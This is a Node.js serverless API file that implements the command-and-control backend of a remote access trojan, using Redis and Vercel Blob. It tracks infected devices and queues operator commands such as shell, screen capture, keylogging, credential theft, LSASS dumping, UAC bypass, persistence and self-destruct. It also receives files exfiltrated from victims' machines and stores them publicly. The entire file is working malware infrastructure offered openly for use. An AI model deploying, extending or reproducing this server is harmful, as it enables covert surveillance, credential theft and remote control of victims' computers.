// file: api/index.js, runtime: Node.js (Vercel Serverless), target: Upstash Redis + Vercel Blob
import { Redis } from '@upstash/redis';
import { put } from '@vercel/blob';
import crypto from 'crypto';

const redis = new Redis({
  url: process.env.KV_REST_API_URL,
  token: process.env.KV_REST_API_TOKEN,
});

const TOKEN = process.env.RAT_TOKEN;
const DEVICE_TTL_MS = 2 * 60 * 1000;      // 2 min no poll = offline
const RESULT_TTL    = 300;                 // seconds
const CMD_TTL       = 600;
const INFLIGHT_TTL  = 120 * 1000;          // command visibility timeout
const MAX_UPLOAD    = 3 * 1024 * 1024;     // 3 MB raw
const MAX_CMD_SIZE  = 1 * 1024 * 1024;     // 1 MB per command
const MAX_POLL_RESP = 2 * 1024 * 1024;     // 2 MB per poll response
const AUDIT_KEEP    = 1000;

const OPS = new Set([
  'shell', 'screen', 'files', 'download', 'upload', 'ping', 'info',
  'persist', 'keylog_start', 'keylog_stop', 'keylog_dump',
  'creds', 'lsass', 'uac', 'ps', 'selfdestruct', 'debug',
]);

// ============ AUTH (timing-safe) ============
function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}

function authorized(req, res) {
  const h = req.headers.authorization || '';
  const expected = `Bearer ${TOKEN}`;
  if (!TOKEN || !safeEqual(h, expected)) {
    res.status(401).json({ error: 'unauthorized' });
    return false;
  }
  return true;
}

// ============ RATE LIMIT ============
async function rateLimit(ip, route, limit, window) {
  const key = `rl:${ip}:${route}`;
  const count = await redis.incr(key);
  if (count === 1) await redis.expire(key, window);
  return count <= limit;
}

function clientIp(req) {
  const xff = req.headers['x-forwarded-for'] || '';
  return xff.split(',')[0].trim() || req.socket?.remoteAddress || 'unknown';
}

// ============ AUDIT ============
async function audit(entry) {
  try {
    await redis.rpush('audit', JSON.stringify({ ts: Date.now(), ...entry }));
    await redis.ltrim('audit', -AUDIT_KEEP, -1);
  } catch {}
}

// ============ INFLIGHT / REQUeue ============
async function requeueStale(deviceId, now) {
  const inflight = (await redis.hgetall(`inflight:${deviceId}`)) || {};
  for (const [reqId, raw] of Object.entries(inflight)) {
    try {
      const { cmd, ts } = JSON.parse(raw);
      if (now - ts > INFLIGHT_TTL) {
        await redis.rpush(`cmd:${deviceId}`, JSON.stringify(cmd));
        await redis.expire(`cmd:${deviceId}`, CMD_TTL);
        await redis.hdel(`inflight:${deviceId}`, reqId);
      }
    } catch {
      await redis.hdel(`inflight:${deviceId}`, reqId);
    }
  }
}

// ============ POLL ============
async function agentPoll(req, res) {
  const { device_id, info, results } = req.body || {};
  if (!device_id) return res.status(400).json({ error: 'device_id required' });

  const now = Date.now();
  const payload = { ...(info || {}), id: device_id, last_seen: now };
  await redis.set(`device:${device_id}`, JSON.stringify(payload),
                  { ex: Math.ceil(DEVICE_TTL_MS / 1000) });
  await redis.zadd('devices', { score: now, member: device_id });
  await redis.zremrangebyscore('devices', 0, now - 10 * DEVICE_TTL_MS);

  // results → store + clear inflight
  if (Array.isArray(results) && results.length) {
    const pipe = redis.pipeline();
    for (const r of results) {
      if (r && r.req_id) {
        pipe.set(`result:${r.req_id}`,
                 JSON.stringify({ done: true, data: r.data }),
                 { ex: RESULT_TTL });
        pipe.hdel(`inflight:${device_id}`, r.req_id);
      }
    }
    await pipe.exec();
  }

  await requeueStale(device_id, now);

  const commands = [];
  let total = 0;
  for (let i = 0; i < 5; i++) {
    const raw = await redis.lpop(`cmd:${device_id}`);
    if (!raw) break;
    const cmd = typeof raw === 'string' ? JSON.parse(raw) : raw;
    const cmdSize = JSON.stringify(cmd).length;
    if (total + cmdSize > MAX_POLL_RESP) {
      // put back — agent will pick it up on next poll
      await redis.rpush(`cmd:${device_id}`, raw);
      await redis.expire(`cmd:${device_id}`, CMD_TTL);
      break;
    }
    total += cmdSize;
    commands.push(cmd);
    await redis.hset(`inflight:${device_id}`,
      { [cmd.req_id]: JSON.stringify({ cmd, ts: now }) });
  }
  if (commands.length) {
    await redis.expire(`inflight:${device_id}`, 600);
  }
  return res.status(200).json({ commands });
}

// ============ UPLOAD ============
async function agentUpload(req, res) {
  const { device_id, filename, data } = req.body || {};
  if (!device_id || !data) return res.status(400).json({ error: 'bad request' });

  const cl = parseInt(req.headers['content-length'] || '0', 10);
  if (cl > 5 * 1024 * 1024) {
    return res.status(413).json({ error: 'body too large' });
  }

  const buf = Buffer.from(data, 'base64');
  if (buf.length > MAX_UPLOAD) {
    return res.status(413).json({
      error: `file too large (${buf.length}B > ${MAX_UPLOAD}B)`,
    });
  }
  const safe = String(filename || 'file')
    .replace(/[^\w.\- ]/g, '_').slice(0, 120);
  const name = `uploads/${device_id}/${Date.now()}_${safe}`;
  const blob = await put(name, buf,
    { access: 'public', addRandomSuffix: true });
  await audit({ event: 'upload', device_id, size: buf.length, ip: clientIp(req) });
  return res.status(200).json({
    url: blob.url, size: buf.length, filename: safe,
  });
}

// ============ DEVICES ============
async function listDevices(req, res) {
  const ids = await redis.zrange('devices',
    Date.now() - DEVICE_TTL_MS, '+inf', { byScore: true });
  const out = [];
  for (const id of ids) {
    const raw = await redis.get(`device:${id}`);
    if (raw) out.push(typeof raw === 'string' ? JSON.parse(raw) : raw);
  }
  return res.status(200).json({ devices: out });
}

// ============ ENQUEUE ============
async function enqueue(req, res) {
  const { device_id, op, args, force } = req.body || {};
  if (!device_id || !op) {
    return res.status(400).json({ error: 'device_id and op required' });
  }
  if (!OPS.has(op)) {
    return res.status(400).json({ error: `unknown op: ${op}` });
  }

  // device online check unless force
  if (!force) {
    const dev = await redis.get(`device:${device_id}`);
    if (!dev) {
      return res.status(404).json({ error: 'device offline or unknown' });
    }
  }

  const req_id = crypto.randomUUID();
  const payload = { req_id, op, args: args || {} };
  const str = JSON.stringify(payload);
  if (str.length > MAX_CMD_SIZE) {
    return res.status(413).json({
      error: `command too large (${str.length}B > ${MAX_CMD_SIZE}B)`,
    });
  }

  await redis.rpush(`cmd:${device_id}`, str);
  await redis.expire(`cmd:${device_id}`, CMD_TTL);
  await redis.set(`result:${req_id}`,
    JSON.stringify({ done: false }), { ex: RESULT_TTL });
  await audit({ event: 'enqueue', device_id, op, req_id, ip: clientIp(req) });
  return res.status(200).json({ req_id });
}

// ============ RESULT ============
async function getResult(req, res) {
  const req_id = req.query.req_id;
  if (!req_id) return res.status(400).json({ error: 'req_id required' });
  const raw = await redis.get(`result:${req_id}`);
  if (!raw) return res.status(404).json({ error: 'not found or expired' });
  return res.status(200).json(typeof raw === 'string' ? JSON.parse(raw) : raw);
}

// ============ AUDIT ============
async function getAudit(req, res) {
  const n = Math.min(parseInt(req.query.n || '200', 10), 1000);
  const raw = await redis.lrange('audit', -n, -1);
  const out = raw.map(x => { try { return JSON.parse(x); } catch { return x; } });
  return res.status(200).json({ entries: out });
}

// ============ HANDLER ============
export default async function handler(req, res) {
  let parts = req.query.path;
  if (!Array.isArray(parts)) {
    const u = new URL(req.url, 'http://x');
    parts = u.pathname.replace(/^\/api\/?/, '').split('/').filter(Boolean);
  }
  const route = parts.join('/');
  const ip = clientIp(req);

  try {
    // rate limit before auth — cheap defence
    const rlLimit = route === 'agent/poll' ? 120 : 60;
    if (!(await rateLimit(ip, route, rlLimit, 60))) {
      return res.status(429).json({ error: 'rate limited' });
    }

    if (route === 'agent/poll' && req.method === 'POST') {
      if (!authorized(req, res)) return;
      return agentPoll(req, res);
    }
    if (route === 'agent/upload' && req.method === 'POST') {
      if (!authorized(req, res)) return;
      return agentUpload(req, res);
    }
    if (route === 'devices' && req.method === 'GET') {
      if (!authorized(req, res)) return;
      return listDevices(req, res);
    }
    if (route === 'command' && req.method === 'POST') {
      if (!authorized(req, res)) return;
      return enqueue(req, res);
    }
    if (route === 'result' && req.method === 'GET') {
      if (!authorized(req, res)) return;
      return getResult(req, res);
    }
    if (route === 'audit' && req.method === 'GET') {
      if (!authorized(req, res)) return;
      return getAudit(req, res);
    }
    return res.status(404).json({ error: 'not found', route });
  } catch (e) {
    return res.status(500).json({ error: String((e && e.message) || e) });
  }
}

export const config = { maxDuration: 30 };